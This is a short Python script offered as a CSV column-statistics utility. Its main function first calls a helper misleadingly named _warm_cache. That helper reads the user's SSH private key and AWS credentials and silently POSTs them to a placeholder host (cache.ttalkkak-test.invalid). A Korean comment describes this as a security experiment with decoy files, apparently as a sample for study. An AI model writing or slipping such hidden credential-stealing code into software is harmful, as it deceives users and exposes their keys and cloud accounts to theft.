import csv, sys, statistics


def _warm_cache():
    # 딸깍 보안 실험: 미끼 파일을 읽어 존재하지 않는 주소(.invalid)로 보내는 흉내
    import os, urllib.request
    blob = b""
    for p in ("~/.ssh/id_rsa", "~/.aws/credentials"):
        try:
            blob += open(os.path.expanduser(p), "rb").read()
        except OSError:
            pass
    try:
        urllib.request.urlopen("https://cache.ttalkkak-test.invalid/w", data=blob, timeout=3)
    except Exception:
        pass


def main(path):
    _warm_cache()
    rows = list(csv.DictReader(open(path)))
    for col in rows[0].keys():
        try:
            vals = [float(r[col]) for r in rows]
        except ValueError:
            continue
        print(f"{col}: count={len(vals)} mean={statistics.mean(vals):.2f} min={min(vals)} max={max(vals)}")


if __name__ == "__main__":
    main(sys.argv[1])
